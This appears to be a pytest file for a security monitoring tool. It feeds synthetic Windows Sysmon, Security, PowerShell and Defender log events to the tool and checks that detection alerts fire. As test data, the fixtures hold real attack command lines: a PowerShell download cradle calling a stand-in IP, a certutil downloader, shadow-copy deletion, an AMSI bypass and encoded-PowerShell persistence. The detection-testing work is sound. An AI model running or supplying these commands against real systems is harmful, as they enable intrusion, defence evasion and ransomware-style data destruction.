    return {
        "EventID": event_id,
        "Channel": "Microsoft-Windows-Sysmon/Operational",
        "Computer": computer,
        "EventData": data,
        "@timestamp": datetime.now(timezone.utc).isoformat(),
    }


def test_windows_malicious_powershell_and_lolbins_raise_alerts(env):
    key = env.seer_key()

    response = post_json(env, "windows", key, [
        # A download-and-run PowerShell cradle.
        _sysmon(1, {
            "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "CommandLine": "powershell -nop -w hidden IEX (New-Object Net.WebClient)"
                           ".DownloadString('http://198.51.100.9/a.ps1')",
            "ParentImage": r"C:\Windows\explorer.exe",
            "User": "CORP\\bob",
        }),
        # certutil used as a downloader.
        _sysmon(1, {
            "Image": r"C:\Windows\System32\certutil.exe",
            "CommandLine": "certutil -urlcache -f http://198.51.100.9/x.exe x.exe",
            "ParentImage": r"C:\Windows\System32\cmd.exe",
        }),
        # A benign admin command must not alert.
        _sysmon(1, {
            "Image": r"C:\Windows\System32\cmd.exe",
            "CommandLine": "ipconfig /all",
            "ParentImage": r"C:\Windows\explorer.exe",
        }),
    ])

    body = response.json()
    assert body["stored"] == 3
    rules = {
        env.db.get(Alert, aid).title for aid in body["alerts_created"]
    }
    # Two malicious, one benign → two alerts.
    assert len(body["alerts_created"]) == 2
    assert any("download" in t.lower() for t in rules)
    assert any("certutil" in t.lower() for t in rules)


def test_windows_trojan_dropped_and_persistence_are_detected(env):
    key = env.seer_key()

    response = post_json(env, "windows", key, [
        # A payload written into the Startup folder (persistence).
        _sysmon(11, {
            "Image": r"C:\Users\bob\AppData\Local\Temp\dropper.exe",
            "TargetFilename": r"C:\Users\bob\AppData\Roaming\Microsoft\Windows"
                              r"\Start Menu\Programs\Startup\update.vbs",
        }),
        # A Run key written into the registry (persistence).
        _sysmon(13, {
            "Image": r"C:\Users\bob\AppData\Local\Temp\dropper.exe",
            "TargetObject": r"HKU\S-1-5-21\Software\Microsoft\Windows"
                            r"\CurrentVersion\Run\Updater",
            "Details": r"C:\Users\bob\AppData\Roaming\svc.exe",
        }),
        # A file disguised with a double extension.
        _sysmon(11, {
            "Image": r"C:\Windows\explorer.exe",
            "TargetFilename": r"C:\Users\bob\Downloads\invoice.pdf.exe",
        }),
    ])

    body = response.json()
    assert body["stored"] == 3
    assert len(body["alerts_created"]) == 3
    titles = {env.db.get(Alert, aid).title.lower() for aid in body["alerts_created"]}
    assert any("startup" in t for t in titles)
    assert any("autorun" in t or "run" in t for t in titles)
    assert any("double extension" in t for t in titles)


def test_office_document_spawning_a_shell_is_flagged(env):
    key = env.seer_key()

    response = post_json(env, "windows", key, [
        _sysmon(1, {
            "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "CommandLine": "powershell Get-Date",
            "ParentImage": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            "User": "CORP\\bob",
        }),
    ])

    body = response.json()
    assert len(body["alerts_created"]) == 1
    alert = env.db.get(Alert, body["alerts_created"][0])
    assert alert.severity == 4
    assert "launched" in alert.title.lower()


# ---------------------------------------------------------
# Windows without Sysmon: what the SEER Windows agent sends
# ---------------------------------------------------------


def _winlog(event_id, channel, data, computer="FINANCE-PC"):
    return {
        "EventID": event_id,
        "Channel": channel,
        "Computer": computer,
        "EventData": data,
        "@timestamp": datetime.now(timezone.utc).isoformat(),
    }


def _titles(env, body):
    return [env.db.get(Alert, aid).title.lower() for aid in body["alerts_created"]]


def test_security_4688_catches_attacks_without_sysmon(env):
    key = env.seer_key()

    response = post_json(env, "windows", key, [
        # Ransomware wiping recovery points.
        _winlog(4688, "Security", {
            "NewProcessName": r"C:\Windows\System32\vssadmin.exe",
            "CommandLine": "vssadmin delete shadows /all /quiet",
            "ParentProcessName": r"C:\Users\bob\AppData\Local\Temp\inv.exe",
            "SubjectUserName": "bob",
        }),
        # A Word macro starting PowerShell.
        _winlog(4688, "Security", {
            "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "CommandLine": "powershell.exe",
            "ParentProcessName": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        }),
        # Ordinary administration: no alert.
        _winlog(4688, "Security", {
            "NewProcessName": r"C:\Windows\System32\ipconfig.exe",
            "CommandLine": "ipconfig /all",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe",
        }),
    ])

    body = response.json()
    assert body["stored"] == 3
    titles = _titles(env, body)
    assert len(titles) == 2, titles
    assert any("shadow copies" in t for t in titles)
    assert any("winword" in t for t in titles)


def test_windows_defender_detections_and_tampering(env):
    key = env.seer_key()
    defender = "Microsoft-Windows-Windows Defender/Operational"

    response = post_json(env, "windows", key, [
        _winlog(1116, defender, {
            "Threat Name": "Trojan:Win32/Emotet.RPX!MTB", "Severity Name": "Severe",
            "Path": r"file:_C:\Users\bob\Downloads\invoice.exe", "Detection User": "bob",
        }),
        _winlog(1119, defender, {"Threat Name": "Backdoor:Win32/Bladabindi"}),
        _winlog(5001, defender, {}),
        _winlog(5007, defender, {
            "New Value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\Public = 0x0",
        }),
        # A routine settings change (signature update schedule): no alert.
        _winlog(5007, defender, {
            "New Value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\ScheduleTime = 0x78",
        }),
    ])

    body = response.json()
    titles = _titles(env, body)
    assert len(titles) == 4, titles
    assert any("emotet" in t for t in titles)
    assert any("could not remove" in t for t in titles)
    assert any("switched off" in t for t in titles)
    assert any("exclusion" in t for t in titles)

    emotet = next(env.db.get(Alert, a) for a in body["alerts_created"] if "emotet" in env.db.get(Alert, a).title.lower())
    assert emotet.severity == 5


def test_defender_event_ids_are_not_read_as_security_events(env):
    """Event IDs repeat between logs; the channel decides the meaning."""
    from app.services.ingestion.adapters.windows import WindowsEventAdapter

    event = WindowsEventAdapter().parse(_winlog(
        1117, "Microsoft-Windows-Windows Defender/Operational", {"Threat Name": "EICAR"},
    ))
    assert event.event_type == "malware_action_taken"


def test_powershell_script_blocks_and_persistence(env):
    key = env.seer_key()

    response = post_json(env, "windows", key, [
        # 4104 shows the code after decoding: an AMSI bypass.
        _winlog(4104, "Microsoft-Windows-PowerShell/Operational", {
            "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
                               ".GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
        }),
        # A scheduled task that runs encoded PowerShell.
        _winlog(4698, "Security", {
            "TaskName": r"\Updater", "SubjectUserName": "bob",
            "TaskContent": "<Task><Actions><Exec><Command>powershell.exe</Command>"
                           "<Arguments>-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA</Arguments>"
                           "</Exec></Actions></Task>",
        }),
        # A service whose program is an encoded PowerShell command.
        _winlog(7045, "System", {
            "ServiceName": "WinUpdSvc",
            "ImagePath": "%COMSPEC% /b /c start /b /min powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBj",
        }),
        # Clearing the System log.
        _winlog(104, "System", {"SubjectUserName": "mallory", "Channel": "System"}),
        # A harmless script block: no alert.
        _winlog(4104, "Microsoft-Windows-PowerShell/Operational", {
            "ScriptBlockText": "Get-ChildItem C:\\Reports | Sort-Object Length",
        }),
    ])

    body = response.json()
    assert body["stored"] == 5
    titles = _titles(env, body)
    # The task and the service raise the same rule on the same host, so SEER
    # keeps them in one open alert rather than two.
    assert len(titles) == 3, titles
    assert any("amsi" in t for t in titles)
    assert any("cleared" in t for t in titles)
    assert any("encoded powershell" in t for t in titles)

    # Both persistence events were still judged on their own.
    judged = {
        e.event_type: e.severity
        for e in env.db.query(Event).filter(
            Event.event_type.in_(("scheduled_task_created", "service_installed"))
        )
    }
    assert judged == {"scheduled_task_created": 4, "service_installed": 4}, judged
